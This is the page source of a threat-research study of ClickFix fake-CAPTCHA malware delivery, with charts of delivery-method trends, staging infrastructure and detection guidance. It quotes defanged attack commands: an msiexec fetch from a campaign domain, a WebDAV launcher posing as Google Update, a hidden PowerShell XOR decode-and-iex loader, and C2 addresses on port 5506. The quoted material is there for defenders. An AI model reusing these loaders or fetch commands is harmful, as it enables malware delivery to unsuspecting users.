---
layout: default
title: "ClickFix delivery and MaaS"
description: "Changes in ClickFix delivery, source-reported endpoint cases and the evidence needed to trace the handoff."
permalink: /trends/clickgrab/
---

<style>
/* ── Page layout ────────────────────────────────────────────────────────── */
.cg-page { }
.cg-page h1 { font-size: 1.6rem; font-weight: 700; margin-bottom: .25rem; } /* color: theme-arcade.css accent */
.cg-page h2 { font-size: 1.15rem; font-weight: 700; color: var(--text); margin: 2.5rem 0 .75rem; border-bottom: 1px solid transparent; border-image: linear-gradient(to right, var(--accent), var(--border) 35%, transparent) 1; padding-bottom: .4rem; }
.cg-page h3 { font-size: 1rem; font-weight: 600; color: var(--text); margin: 1.5rem 0 .5rem; }
.cg-page p, .cg-page li { color: var(--text-muted); font-size: .9rem; line-height: 1.7; }
.cg-page a { color: var(--link); }
.cg-meta { color: var(--text-muted); font-size: .8rem; margin-bottom: 1.75rem; }

/* ── Stats row ──────────────────────────────────────────────────────────── */
.cg-stats { display: flex; gap: 1rem; flex-wrap: wrap; margin: 1.25rem 0 2rem; }
.cg-stat  { flex: 1 1 140px; background: var(--bg-card); border: 1px solid var(--border); border-radius: 8px; padding: .85rem 1rem; box-shadow: 0 4px 16px rgba(0,0,0,0.25), inset 0 1px 0 rgba(255,255,255,0.04); }
.cg-stat-val { font-size: 1.85rem; font-weight: 700; color: var(--text); font-family: var(--font-mono); line-height: 1.2; }
.cg-stat-lbl { font-size: .72rem; color: var(--text-muted); margin-top: .2rem; text-transform: uppercase; letter-spacing: .04em; }

/* ── Framework chain map ────────────────────────────────────────────────── */
.cg-chain { display: flex; align-items: flex-start; gap: 0; flex-wrap: wrap; margin: 1.5rem 0 2rem; }
.cg-chain-stage {
  flex: 1 1 90px; min-width: 80px;
  border: 1px solid var(--border); border-radius: 6px;
  padding: .6rem .5rem; text-align: center; background: var(--bg-card);
  position: relative;
}
.cg-chain-stage + .cg-chain-stage { margin-left: -1px; border-radius: 0; }
.cg-chain-stage:first-child { border-radius: 6px 0 0 6px; }
.cg-chain-stage:last-child  { border-radius: 0 6px 6px 0; }
.cg-chain-stage--blind  { border-top: 3px solid var(--border); }
.cg-chain-stage--t1     { border-top: 3px solid var(--high);     box-shadow: inset 0 3px 10px -5px rgba(227,179,65,0.4); }
.cg-chain-stage--t2     { border-top: 3px solid var(--accent);   box-shadow: inset 0 3px 10px -5px rgba(240,136,62,0.4); }
.cg-chain-stage--t3     { border-top: 3px solid var(--critical); box-shadow: inset 0 3px 10px -5px rgba(218,54,51,0.4); }
.cg-chain-label { font-size: .72rem; font-weight: 600; color: var(--text); line-height: 1.3; display: block; }
.cg-chain-sub   { font-size: .62rem; color: var(--text-muted); margin-top: .25rem; display: block; }
.cg-tier-badge  { display: inline-block; font-size: .6rem; font-weight: 700; padding: .1rem .35rem; border-radius: 3px; margin-top: .35rem; letter-spacing: .03em; }
.cg-tier-blind  { background: var(--bg-input); color: var(--text-muted); }
.cg-tier-t1     { background: rgba(227,179,65,.15);  color: var(--high); }
.cg-tier-t2     { background: rgba(240,136,62,.15);  color: var(--accent); }
.cg-tier-t3     { background: rgba(218,54,51,.15);   color: var(--critical); }
.cg-chain-arrow {
  align-self: center; flex: 0 0 auto;
  color: var(--border); font-size: 1.2rem; padding: 0 .1rem; margin-top: -2px;
}

/* ── Chart containers ───────────────────────────────────────────────────── */
.cg-chart-wrap { background: var(--bg-card); border: 1px solid var(--border); border-radius: 8px; padding: 1rem 1rem .5rem; margin: 1rem 0 1.75rem; overflow-x: auto; }
.cg-chart-title { font-size: .75rem; font-weight: 600; color: var(--text-muted); text-transform: uppercase; letter-spacing: .05em; margin-bottom: .5rem; }

/* ── Callout boxes ──────────────────────────────────────────────────────── */
.cg-callout { border-radius: 6px; padding: .85rem 1rem; margin: .75rem 0; font-size: .875rem; border-left: 3px solid; }
.cg-callout--warn  { background: rgba(227,179,65,.08);  border-color: var(--high);     color: var(--text); box-shadow: inset 3px 0 12px -5px rgba(227,179,65,0.35); }
.cg-callout--alert { background: rgba(218,54,51,.08);   border-color: var(--critical); color: var(--text); box-shadow: inset 3px 0 12px -5px rgba(218,54,51,0.35); }
.cg-callout--info  { background: rgba(56,139,253,.08);  border-color: var(--low);      color: var(--text); box-shadow: inset 3px 0 12px -5px rgba(56,139,253,0.35); }
.cg-callout--tip   { background: rgba(63,185,80,.08);   border-color: var(--medium);   color: var(--text); box-shadow: inset 3px 0 12px -5px rgba(63,185,80,0.35); }
.cg-callout strong { color: var(--text); }

/* ── Staging domain table ───────────────────────────────────────────────── */
.cg-table { width: 100%; border-collapse: collapse; font-size: .85rem; margin: .75rem 0 1.5rem; }
.cg-table th { text-align: left; color: var(--text-muted); font-size: .72rem; text-transform: uppercase; letter-spacing: .04em; border-bottom: 1px solid var(--border); padding: .4rem .6rem; font-weight: 600; }
.cg-table td { padding: .45rem .6rem; border-bottom: 1px solid var(--border); color: var(--text); font-family: var(--font-mono); font-size: .82rem; transition: background .1s; }
.cg-table tr:hover td { background: rgba(255,255,255,0.02); }
.cg-table tr:last-child td { border-bottom: none; }
.cg-badge-cdn  { display: inline-block; background: rgba(227,179,65,.15); color: var(--high);     font-size: .65rem; font-weight: 700; padding: .1rem .3rem; border-radius: 3px; letter-spacing: .03em; }
.cg-badge-ip   { display: inline-block; background: rgba(240,136,62,.15); color: var(--accent);  font-size: .65rem; font-weight: 700; padding: .1rem .3rem; border-radius: 3px; letter-spacing: .03em; }
.cg-badge-bp   { display: inline-block; background: rgba(218,54,51,.15);  color: var(--critical); font-size: .65rem; font-weight: 700; padding: .1rem .3rem; border-radius: 3px; letter-spacing: .03em; }
.cg-badge-comp { display: inline-block; background: rgba(139,92,246,.15); color: #8b5cf6;         font-size: .65rem; font-weight: 700; padding: .1rem .3rem; border-radius: 3px; letter-spacing: .03em; }

/* ── Recommendation list ────────────────────────────────────────────────── */
.cg-rec { display: flex; gap: .75rem; align-items: flex-start; padding: .6rem 0; border-bottom: 1px solid var(--border); }
.cg-rec:last-child { border-bottom: none; }
.cg-rec-tier { flex: 0 0 62px; }
.cg-rec-body { flex: 1; font-size: .875rem; color: var(--text-muted); }
.cg-rec-body strong { color: var(--text); display: block; margin-bottom: .2rem; }
.cg-rec-examples { margin-top: .5rem; }
.cg-rec-examples-toggle {
  background: none; border: none; cursor: pointer; padding: 0;
  display: flex; align-items: center; gap: .3rem;
  color: var(--text-dim); font-size: .78rem; font-family: inherit;
}
.cg-rec-examples-toggle:hover { color: var(--text-muted); }

/* ── Detection rec cards (matches edge exploits page) ── */
.det-rec {
  background: var(--bg-card); border: 1px solid var(--border);
  border-radius: 6px; margin: 1rem 0; overflow: hidden;
}
.det-rec-header {
  display: flex; align-items: flex-start; gap: 0.8rem;
  padding: 1rem 1.2rem;
}
.det-rec-tier {
  font-family: var(--font-mono); font-size: 0.65rem;
  font-weight: 700; letter-spacing: 0.08em;
  padding: 3px 10px; border-radius: 3px;
  white-space: nowrap; margin-top: 2px; flex-shrink: 0;
}
.det-rec-title { font-weight: 600; color: var(--text); font-size: 0.92rem; line-height: 1.4; }
.det-rec-desc { color: var(--text-muted); font-size: 0.85rem; margin-top: 0.3rem; line-height: 1.5; }
.det-rec details { padding: 0 1.2rem; margin: 0; }
.det-rec details[open] { padding-bottom: 1rem; }
.det-rec summary {
  font-family: var(--font-mono); font-size: 0.75rem;
  color: var(--text-muted); cursor: pointer; margin: 0; padding: 0.5rem 0;
  list-style: none; display: flex; align-items: center; gap: 0.4rem;
}
.det-rec summary::-webkit-details-marker { display: none; }
.det-rec summary::before { content: "›"; color: var(--text-dim); transition: transform .15s; }
details[open] > summary::before { transform: rotate(90deg); }
details[open] > summary { margin-bottom: 0.4rem; }
.tier-1  { background: rgba(218,54,51,0.15);  color: var(--critical); }
.tier-2  { background: rgba(240,136,62,0.15);  color: var(--accent); }
.tier-na { background: rgba(107,114,128,0.15); color: var(--text-muted); }
</style>

<link rel="stylesheet" href="{{ '/assets/css/trend-study.css' | relative_url }}">
<script type="module" src="{{ '/assets/js/trend-study.mjs' | relative_url }}"></script>
<noscript><style>.study-chart .cg-chart-wrap, .study-chart-hint { display:none; } .study-article .cg-infra-detail-row { display:table-row; }</style></noscript>
{% assign archive = site.data.clickgrab_trends %}
{% assign monthly = archive.domain_monthly %}
{% assign may = monthly | where: 'month', '2026-05' | first %}
{% assign nov = monthly | where: 'month', '2025-11' | first %}
{% assign june = monthly | where: 'month', '2026-06' | first %}
{% assign july = monthly | where: 'month', '2026-07' | first %}

<div class="study-layout study-reading-layout">
  <header class="study-opening" id="overview">
    <nav class="study-breadcrumb" aria-label="Breadcrumb">
      <a href="{{ '/trends/' | relative_url }}">Trends</a><span aria-hidden="true">/</span><span>Delivery research</span>
    </nav>
    <h1>ClickFix delivery and MaaS</h1>
    <div id="research-brief">
      <p class="study-deck" data-research-question="findings">ClickFix delivery shifted from download-heavy commands toward inline text. Remote methods regained share in a partial July window.</p>
      <p class="study-prose">ClickGrab recorded {{ archive.meta.total_reports }} nightly reports and {{ archive.meta.total_sites_crawled }} crawled sites from {{ archive.meta.date_range | escape }}. The separate command classification uses ClickFix Hunter data, August 2025 to partial July 2026.</p>
      <p class="study-decision"><strong>For defenders</strong> Trace the user interaction into its interpreter session. Use runtime or installer evidence to verify what followed.</p>
    </div>
  </header>

  <nav class="study-nav" id="trends-nav" aria-label="In this study" data-study-nav>
    <details>
      <summary>In this study</summary>
      <ol>
        <li><a href="#distribution">Distribution</a></li>
        <li><a href="#delivery-evolution">Delivery evolution</a></li>
        <li><a href="#reported-cases">Reported cases</a></li>
        <li><a href="#framework">Windows boundaries</a></li>
        <li><a href="#defensive-strategy">Defensive strategy</a></li>
        <li><a href="#evidence-sources">Evidence and sources</a></li>
      </ol>
    </details>
  </nav>

  <article class="cg-page study-article" aria-label="ClickFix research">
    <section class="study-chapter" id="distribution" aria-labelledby="distribution-title">
      <h2 id="distribution-title" data-trend-question="consistency">What remains behaviorally consistent?</h2>
      <p class="study-lead">Which evidence follows the delivery service, and which evidence follows an affected endpoint?</p>
      <details class="study-disclosure study-collection">
        <summary>Sources and collection scope</summary>
        <dl class="study-scope">
          <div><dt>Classified commands</dt><dd>ClickFix Hunter · August 2025 to July 2026. July is partial.</dd></div>
          <div><dt>Crawl observations</dt><dd>ClickGrab · {{ archive.meta.date_range | escape }}.</dd></div>
          <div><dt>Incident reports</dt><dd>eSentire · ErrTraffic published August 2026 and ROMULUS observed November 2026.</dd></div>
        </dl>
      </details>
      <p class="study-prose" data-research-question="delivery">The reported ClickFix routes both require a user-session handoff to an interpreter. Delivery services, hosting and later runtime operations vary. Shared branding or hosting supplies an investigation lead. The reviewed sources leave shared ownership and campaign lineage open.</p>
      <h3 id="staging">Where archived commands point</h3>
      <p class="study-prose">ClickGrab records staging references, including shared CDN and managed-hosting services. Check the requested path and correlate it with the originating process before treating the infrastructure as evidence of execution.</p>
      <details class="study-disclosure" data-preview-omit="archive">
  <summary>Historical staging observations and infrastructure table</summary>
  <div class="study-disclosure-body">
<p>Where the payloads actually live. CDN-hosted staging defeats domain-reputation blocking because the infrastructure <em>is</em> legitimate web hosting. You can't blocklist <code>raw.githubusercontent.com</code> without breaking your developers' workflows. Detection has to be contextual. A network appliance fetching a shell script from GitHub and piping it to bash is anomalous regardless of the domain.</p>

<div style="overflow-x:auto;">
<table class="cg-table">
  <thead>
    <tr>
      <th></th>
      <th>Domain / IP</th>
      <th>Payloads</th>
      <th>Type</th>
      <th>Blind spot</th>
    </tr>
  </thead>
  <tbody>
    {% for d in site.data.clickgrab_trends.staging_domains %}
    <tr class="cg-infra-row">
      <td style="padding:.45rem .25rem .45rem .4rem;width:1.2rem;">
        <button class="cg-infra-toggle" aria-expanded="false"
                data-target="infra-detail-{{ forloop.index }}"
                aria-label="Show details for {{ d.domain }}">
          <span class="collapsible-chevron">›</span>
        </button>
      </td>
      <td><code style="font-size:.8rem;">{{ d.domain }}</code></td>
      <td>{{ d.count }}</td>
      <td>
        {% if d.cdn %}<span class="cg-badge-cdn">CDN</span>
        {% elsif d.is_ip %}<span class="cg-badge-ip">IP</span>
        {% elsif d.hosting_type == "bulletproof" %}<span class="cg-badge-bp">BP</span>
        {% elsif d.hosting_type == "compromised" %}<span class="cg-badge-comp">COMP</span>
        {% elsif d.hosting_type == "managed" %}<span class="cg-badge-cdn">MGD</span>
        {% else %}-{% endif %}
      </td>
      <td style="color:var(--text-muted);font-family:inherit;font-size:.8rem;">
        {% if d.cdn %}Shared CDN. Review the requested path and process context before blocking a provider domain.
        {% elsif d.hosting_type == "bulletproof" %}Hosting classification from the archive. Review individual infrastructure before applying an ASN-wide block.
        {% elsif d.hosting_type == "compromised" %}Legitimate site used as payload host - blocking harms the victim domain
        {% elsif d.domain contains "wpengine.com" %}Managed WP hosting - blocklist removes legitimate sites
        {% elsif d.domain contains "blogspot.com" or d.domain contains "blogger.com" %}Google-hosted; domain blocking would block all of Blogger
        {% else %}-{% endif %}
      </td>
    </tr>
    <tr id="infra-detail-{{ forloop.index }}" class="cg-infra-detail-row">
      <td colspan="5" style="padding:0;">
        <div class="cg-infra-detail-body">
          {% if d.asn %}
          <div class="cg-infra-field">
            <span class="cg-infra-field-label">ASN</span>
            <span class="cg-infra-field-val">{{ d.asn }}</span>
          </div>
          {% endif %}
          {% if d.country %}
          <div class="cg-infra-field">
            <span class="cg-infra-field-label">Country{% if d.city %} / City{% endif %}</span>
            <span class="cg-infra-field-val">{{ d.country }}{% if d.city %} · {{ d.city }}{% endif %}</span>
          </div>
          {% endif %}
          <div class="cg-infra-field">
            <span class="cg-infra-field-label">Hosting</span>
            <span class="cg-infra-field-val">
              {% if d.hosting_type == "cdn" %}<span class="cg-badge-hosting-cdn">CDN</span> Legitimate content delivery network
              {% elsif d.hosting_type == "managed" %}<span class="cg-badge-hosting-mgd">Managed</span> Managed hosting (likely compromised)
              {% elsif d.hosting_type == "bulletproof" %}<span class="cg-badge-hosting-bp">Bulletproof</span> Abuse-tolerant VPS / dedicated hosting
              {% elsif d.hosting_type == "compromised" %}<span class="cg-badge-hosting-comp">Compromised</span> Legitimate site abused as staging host
              {% else %}<span class="cg-badge-hosting-unk">Unknown</span>{% endif %}
            </span>
          </div>
          {% unless d.is_ip %}
          <div class="cg-infra-field">
            <span class="cg-infra-field-label">Registered</span>
            <span class="cg-infra-field-val">{% if d.created %}{{ d.created }}{% else %}-{% endif %}</span>
          </div>
          {% if d.registrar %}
          <div class="cg-infra-field">
            <span class="cg-infra-field-label">Registrar</span>
            <span class="cg-infra-field-val">{{ d.registrar }}</span>
          </div>
          {% endif %}
          {% endunless %}
          <div class="cg-infra-field">
            <span class="cg-infra-field-label">Status</span>
            <span class="cg-infra-field-val">
              {% if d.status == "active" %}<span class="cg-badge-status-active">Active</span>
              {% elsif d.status == "taken_down" %}<span class="cg-badge-status-down">Taken down</span>
              {% else %}<span class="cg-badge-status-unknown">Unknown</span>{% endif %}
            </span>
          </div>
          {% if d.dns_history_url %}
          <div class="cg-infra-field">
            <span class="cg-infra-field-label">DNS history</span>
            <span class="cg-infra-field-val"><a href="{{ d.dns_history_url }}" target="_blank" rel="noopener">SecurityTrails →</a></span>
          </div>
          {% endif %}
        </div>
      </td>
    </tr>
    {% endfor %}
  </tbody>
</table>
</div>

<p style="font-size:.75rem;color:var(--text-dim);margin:.25rem 0 .75rem;">Domain names and observation counts are from ClickGrab nightly reports. Hosting type is only classified when verifiable from the domain itself (e.g., <code>*.cdn-website.com</code> = CDN, <code>*.wpengine.com</code> = managed hosting). IP enrichment (ASN, geo, registrar) requires running the enrichment pipeline. Unverified entries show "Unknown."</p>

<div class="cg-callout cg-callout--alert">
  <strong>CDN-hosted staging complicates domain blocking.</strong> <code>irp.cdn-website.com</code> appeared in {{ site.data.clickgrab_trends.staging_domains.first.count }} payload fetches. This is a legitimate CDN used by website builders. Blocking it would impact legitimate sites. Investigate the process-attributed connection and requested path where those records are available. Domain reputation alone leaves the request’s purpose unresolved.
</div>
  </div>
</details>
    </section>

    <section class="study-chapter" id="delivery-evolution" aria-labelledby="delivery-title">
      <h2 id="delivery-title" data-trend-question="change">What is changing?</h2>
      <p class="study-lead">In November 2025, the archive classified {{ nov.msiexec }} of {{ nov.n }} domains under MSIExec. In May 2026, {{ may.no_url }} of {{ may.n }} classified domains had no URL in the captured command. Several remote methods increased in June and appeared again in July’s partial export.</p>
      <p class="study-caveat">The classifications describe archived command text. The absence of a URL leaves later file access, network activity and execution unresolved.</p>
      <p class="study-chart-hint">Scroll charts horizontally or open the values tables.</p>
      <h3 id="volume">How many domains were classified each month?</h3>
      <figure class="study-chart">
<div class="cg-chart-wrap" tabindex="0" role="region" aria-labelledby="volume">
  <div class="cg-chart-title">Classified ClickFix domains per month</div>
  <div id="cg-chart-volume"></div>
</div>
  <figcaption>ClickFix Hunter per-domain command export. Counts are classified domains per month, August 2025 to July 2026. July is partial.</figcaption>
  {% include trend-monthly-values.html rows=monthly partial_month="2026-07" label="Monthly classified domain counts" columns="n:Classified domains" %}
</figure><details class="study-disclosure" data-preview-omit="archive">
  <summary>Volume observations and the November campaign</summary>
  <div class="study-disclosure-body">
<p>Unique malicious ClickFix domains observed per month from the domain dataset. Volume spikes correlate with specific campaigns. The Nov 2025 surge was driven by the <code>shift-art[.]com</code> MSIExec campaign (669 domains).</p>



<div class="cg-callout cg-callout--alert">
  <strong>May 2026: 488 of 528 classified domains had no URL in the captured command.</strong> Up from 65% in April and 40% in March, the no-URL rate has hit a new high. Base64 accounts for 67% of May domains (354/528). The archive also contains this WebDAV-related command: <code>conhost --headless cmd /c "pushd \\IP@port\DavWWWRoot &amp;&amp; start GoogleUpdate"</code> refers to a WebDAV share and a binary presented as Google Update. The command contains no literal URL. Seeing it in the archive leaves the share access and executable start unresolved. Investigate the reported <code>conhost.exe</code> or <code>cmd.exe</code> launch and UNC path with endpoint and network records.
</div>
  </div>
</details>
      <h3 id="cradles">How did delivery-method counts change?</h3>
      <figure class="study-chart">
<div class="cg-chart-wrap" tabindex="0" role="region" aria-labelledby="cradles">
  <div class="cg-chart-title">Monthly counts for six delivery methods</div>
  <div id="cg-chart-cradles"></div>
</div>
  <figcaption>Classified domains per delivery method in the ClickFix Hunter export, August 2025 to partial July 2026. Compare each method with its monthly total in the table. The archive leaves the cause of a change and detector coverage unresolved.</figcaption>
  {% include trend-monthly-values.html rows=monthly partial_month="2026-07" label="Monthly delivery-method counts" columns="n:Total|iwr:IWR|irm:IRM|webclient:WebClient|curl:Curl|msiexec:MSIExec|mshta:MSHTA|vbs:VBS" %}
</figure><details class="study-disclosure" data-preview-omit="archive">
  <summary>December, March and summer observations</summary>
  <div class="study-disclosure-body">
<p>The remote-download branch requires a fetch. This chart shows changes in the download method found in archived commands. Endpoint and network records would be needed to measure execution or detection coverage.</p>



<div class="cg-callout cg-callout--warn">
  <strong>December 2025: WebClient and Curl increased as IWR/IEX declined.</strong> A selector limited to <code>iwr|Invoke-WebRequest</code> would miss those strings. The December distribution shows a change in observed methods. The cause of the shift remains unknown.
</div>

<div class="cg-callout cg-callout--alert">
  <strong>Mar 2026: IWR came back.</strong> In March, the classified export recorded IWR on 65 of 410 domains. Historical reporting includes the <code>verifyhumanbot[.]com</code> / <code>SafeAntiBotsNet</code> activity. The monthly count alone leaves campaign attribution unresolved. The return illustrates why it is worth keeping method-specific and behavior-based hypotheses under review. A candidate that correlates an unusual PowerShell launch with process-attributed egress could apply across multiple download methods. Confirm the process relationship and network fields on representative endpoint events.
</div>

<div class="cg-callout cg-callout--info">
  <strong>Process-attributed egress is a shared observation point on the reported HTTP download routes.</strong> IWR → WebClient → Curl → IWR again. The download method rotated three times in six months. On a route that launches PowerShell, investigate the initiating user session, process lineage and outbound connection together. The archive alone does not establish those endpoint events.
</div>

<div class="cg-callout cg-callout--alert">
  <strong>Summer 2026: rotation back to remote fetch.</strong> About 65% of April and 92% of May classified domains had no URL in the captured text. IWR reached 28% of June domains and 36% of partial July, WebClient reached 15% and 24%, and Curl reached 33% in partial July. No-URL text made up 13 of 106 partial-July domains. MSIExec declined from 25 of 181 April domains to five of 424 in June and zero in partial July. Endpoint records would be needed to measure execution or detector coverage. (July is a partial month, exported mid-month, so treat its shares as directional.)
</div>
  </div>
</details>
      <h3 id="evasion">What changed in the captured text?</h3>
      <figure class="study-chart">
<div class="cg-chart-wrap" tabindex="0" role="region" aria-labelledby="evasion">
  <div class="cg-chart-title">Monthly counts for three command features</div>
  <div id="cg-chart-evasion"></div>
</div>
  <figcaption>Classified domains per command feature in the ClickFix Hunter export, August 2025 to partial July 2026. Features can overlap. Endpoint records are required to confirm execution or later network activity.</figcaption>
  {% include trend-monthly-values.html rows=monthly partial_month="2026-07" label="Monthly command-feature counts" columns="n:Total|no_url:No URL|base64:Base64|hex_xor:Hex-XOR" %}
</figure><details class="study-disclosure" data-preview-omit="archive">
  <summary>Historical command-pattern observations</summary>
  <div class="study-disclosure-body">
<p>The chart counts evasion techniques observed at sites in the collection. Sustained changes and short spikes help prioritize review. The counts leave campaign intent and the effect of defensive controls unresolved.</p>



<div class="cg-callout cg-callout--warn">
  <strong>Self-delete peaked in the winter archive.</strong> The historical observation series recorded 27.4% in December, 2.3% in January and zero by April. Collection coverage limits any conclusion about adoption outside that series. Assess file-write, execution and deletion correlation on local endpoint data.
</div>

<div class="cg-callout cg-callout--warn">
  <strong>The spring inline-encoding wave passed.</strong> Base64 spiked to <strong>67%</strong> of May domains (354/528), almost entirely one token (<code>frombase64string</code>, 352 of 354), then collapsed to near-zero (0% June, 1% July). It barely overlapped hex-XOR (2 of May's 354 base64 domains also used <code>-bxor</code>), which shows limited overlap between those two features in the May archive. Hex-XOR ran its own arc, heavy through April and May (<strong>54% of April domains</strong> at 97/181, still 116 sites in May) before falling off through the summer: 16% June, 0% July. Both features declined in the July snapshot while several remote methods increased. Investigate observable decode-and-execute behavior where the endpoint records show it. <code>[Convert]::FromBase64String</code> piped to <code>iex</code>, the <code>-bxor</code> decode loop, or <code>-enc</code> from an unusual parent. Process and script records can add execution context when collected.
</div>

<div class="cg-callout cg-callout--warn">
  <strong>Mixed-case text declined in the archive.</strong> POWerShEll and PowErsHeLL were most common in the mid-2025 observations. Base64 rose in a later collection window. The series leaves a causal relationship unresolved. Keep case-insensitive matching where appropriate. The chart measures observed command patterns.
</div>
  </div>
</details>
      <h3 id="msiexec">MSIExec delivery in the archive</h3>
      <details class="study-disclosure" data-preview-omit="archive">
  <summary>Campaign counts and Windows Installer context</summary>
  <div class="study-disclosure-body">
<p>In November 2025, the archive associated 669 of 767 classified domains with <code>msiexec /i</code>. Its share fell to 2% by March 2026 after remaining elevated earlier in the quarter. The dataset records monthly cohorts. The shift changed which endpoint behavior an analyst would look for. A selector limited to PowerShell would leave the modeled MSIExec route uncovered. The crawl did not measure detector performance.</p>

<p>The <code>shift-art[.]com</code> campaign drove the surge: 651 domains using fake Cloudflare verification paths. The URL structure alone is worth a detection:</p>

<pre class="logic-block rounded-lg p-4 overflow-x-auto text-[.8rem]"><code>msiexec /i hxxps[://]shift-art[.]com/123/cloudflare/verify/humanverfification/cloudflarechallenge/CustomerID37832738/</code></pre>

<div class="cg-callout cg-callout--alert">
  <strong>Inspect the launch and the fetch separately.</strong> On the reported MSIExec route, investigate the initiating user session, the installer process and the package source. Use process lineage when present. A package fetch alone leaves installer execution and later effects unresolved. Oct 18% → <strong>Nov 87%</strong> → Dec 34% → Jan 24% → Feb 29% → Mar 2% → Apr 14% → 1% or less May through July (0% in July).
</div>

<h3>WScript/VBS: A Failed Diversification (Dec 2025 – Feb 2026)</h3>
<p>VBS appeared in the same collection window. It accounted for 21.9% in December 2025 and 46.3% in January, with zero in March. An archived example used <code>CreateObject("WinHttp.WinHttpRequest.5.1")</code> to fetch payloads via WScript. Its share in this archive declined while WebClient and Curl continued to appear. The cause and the effect of EDR coverage are unverified.</p>
  </div>
</details>
      <h3 id="inline">Commands with no embedded URL</h3>
      <details class="study-disclosure" data-preview-omit="archive">
  <summary>Inline text, remote retrieval and separate runtime evidence</summary>
  <div class="study-disclosure-body">
<p>Here's the finding that changes the detection calculus: <strong>92% of May 2026 domains have no URL in the clipboard command at all.</strong> Up from 28% in August. The archive records the submitted text. An inline route can evaluate input without fetching a separate payload. The absence of a URL in that text leaves later network activity unresolved.</p>

<p>Base64 accounted for 67% of May domains (354/528), and was near zero in the June snapshot while <strong>hex XOR</strong> (<code>$k/$d</code> variable patterns with <code>-bxor</code> decoding, 65 instances in March) held around 16% before fading to zero by July. A newer <strong>WebDAV delivery</strong> variant also appears, using <code>conhost --headless cmd /c "pushd \\IP@port\DavWWWRoot &amp;&amp; start GoogleUpdate"</code>. An archive entry shows the share reference. Host and network records could test whether anything reached it. A separate archived example shows CAPTCHA comments reinforcing the lure:</p>

<pre class="logic-block rounded-lg p-4 overflow-x-auto text-[.8rem]"><code>powershell -w hidden &lt;# I am not a robot - Cloudflare ID: 8e3f2a #&gt; $k='xK9mP2';$d='4a5b6c...';
$b=[byte[]]@();for($i=0;$i-lt$d.Length;$i+=2){$b+=[byte]("0x"+$d.Substring($i,2))-bxor[byte]$k[$i%$k.Length]};
iex([Text.Encoding]::UTF8.GetString($b))</code></pre>

<div class="cg-callout cg-callout--alert">
  <strong>92% of May 2026 domains had no URL in the clipboard command.</strong> That share describes archive content. For inline execution, consider a separate decode-and-execute signal: unusual parent → PowerShell with <code>-enc</code>, <code>-bxor</code> operations, or <code>[Convert]::FromBase64String</code> piped to <code>iex</code>. Evaluate both candidates against their scoped routes. The WebDAV report also motivates separate correlation of process and UNC path evidence.
</div>

<p>In the classified archive, the no-URL share peaked at {{ may.no_url_pct }}% in May, then declined in June and partial July. June recorded {{ june.no_url }} of {{ june.n }} ({{ june.no_url_pct }}%). Partial July recorded {{ july.no_url }} of {{ july.n }} ({{ july.no_url_pct }}%). The <a href="#evasion">historical values table</a> has the complete sequence.</p>

<h3>Port 5506 C2 Infrastructure Cluster</h3>
<p>333 domains call back to port 5506 across 14 IPs in a few /24 ranges. One operator, one port, zero legitimate services using 5506. This is the kind of infrastructure fingerprint that makes network detection easy.</p>

<div class="cg-callout cg-callout--info">
  <strong>Any outbound connection to port 5506 from a workstation is suspicious.</strong> Port 5506 is not used by any common legitimate service. Top nodes: <code>198[.]13[.]158[.]127:5506</code> (186 domains), <code>178[.]17[.]59[.]40:5506</code> (64), <code>78[.]40[.]209[.]164:5506</code> (40).
</div>
  </div>
</details>
    </section>

    <section class="study-chapter" id="reported-cases" aria-labelledby="reported-title">
      <h2 id="reported-title" data-trend-question="procedures">Which downstream procedures are documented?</h2>
      <p class="study-lead" data-research-question="downstream">ROMULUS documents installer and loader activity. ErrTraffic reports a signed-host module load and a later injection target. Verify process ancestry with matching parent and child process instances on the affected host.</p>
      <h3 id="archived-delivery-and-runtime">Archived delivery and endpoint runtime</h3>
      <p class="study-prose">A separate ClickGrab maintainer snapshot found one initial delivery target on 119 of 120 analyzable nights from April 29 to August 26, 2026. Those are recurring crawler observations under a different selection rule. The historical crawl, the snapshot and the incident reports each have their own scope. <a href="https://gist.github.com/MHaggis/8e9afce52acf08663465e83459874cdc/175e2efee3b619b37dc306db46098bf14aa3fa05">ClickGrab maintainer snapshot</a></p>
      <p class="study-prose">A user can submit input to an interpreter that is already running or one opened for the prompt. Look for interpreter evaluation on the endpoint and join it to the user’s session before attributing it to a specific visit. Offensys describes the difference in what each route exposes to process telemetry. Microsoft’s TerminalFix investigation separately reports runtime activity in its own campaign. The historical ClickGrab example still lacks a matching runtime record. <a href="https://offensys.com/blog/detecting-clickfix-move-from-win-r-to-win-x">Offensys route comparison</a> · <a href="https://www.microsoft.com/en-us/security/blog/2026/08/28/terminalfix-campaign-deploys-reverse-tunnel-through-multistage-intrusion/">Microsoft TerminalFix investigation</a></p>
      <details class="study-disclosure">
        <summary>Investigate downstream evidence and relationships</summary>
        <div class="study-disclosure-body">
          {% include trend-evidence-relationships.html study="clickfix" %}
      {% include trend-case-comparison.html %}
      {% include trend-investigation.html study="clickfix" part="workbench" %}
        </div>
      </details>
    </section>

    <section class="study-chapter trend-route-framework" aria-labelledby="framework">
      <h2 id="framework" data-trend-question="boundaries">Which native boundaries remain relevant?</h2>
      <p class="study-lead" data-research-question="boundaries">On the catalog’s modeled Windows routes, the command interpreter must evaluate the submitted input. Starting a new interpreter and submitting input to one that is already running can produce different process evidence.</p>
      <p class="study-prose">An installer action or a loaded DLL describes a later boundary. Confirm the specific process and operation before inferring the effect. A recorded module mapping leaves DLL entry-point execution, the cause of a downstream effect, and the separate injection relationship open.</p>
      <details class="study-disclosure">
  <summary>Platform routes and observation points</summary>
  <div class="study-disclosure-body">
<p>The Windows route modeled here begins when a user submits attacker-supplied input. The launch surface can start an interpreter with that input, or an open terminal can pass it to the existing interpreter. To reach the modeled objective, the interpreter must evaluate the input in that session. The cards show observation points reported across different cases.</p>
<div class="cg-chain" role="list" aria-label="ClickFix observation points">
  <div class="cg-chain-stage cg-chain-stage--blind" role="listitem">
    <span class="cg-chain-label">Lure exposure</span>
    <span class="cg-chain-sub">Fake CAPTCHA / reCAPTCHA page</span>
    <span class="cg-tier-badge cg-tier-blind">LURE DELIVERY</span>
  </div>
  <div class="cg-chain-stage cg-chain-stage--blind" role="listitem">
    <span class="cg-chain-label">JS → clipboard</span>
    <span class="cg-chain-sub">Clipboard content on some lure paths</span>
    <span class="cg-tier-badge cg-tier-blind">CLIPBOARD WRITE</span>
  </div>
  <div class="cg-chain-stage cg-chain-stage--t1" role="listitem">
    <span class="cg-chain-label">Process spawn</span>
    <span class="cg-chain-sub">New interpreter route</span>
    <span class="cg-tier-badge cg-tier-t1">PROCESS START</span>
  </div>
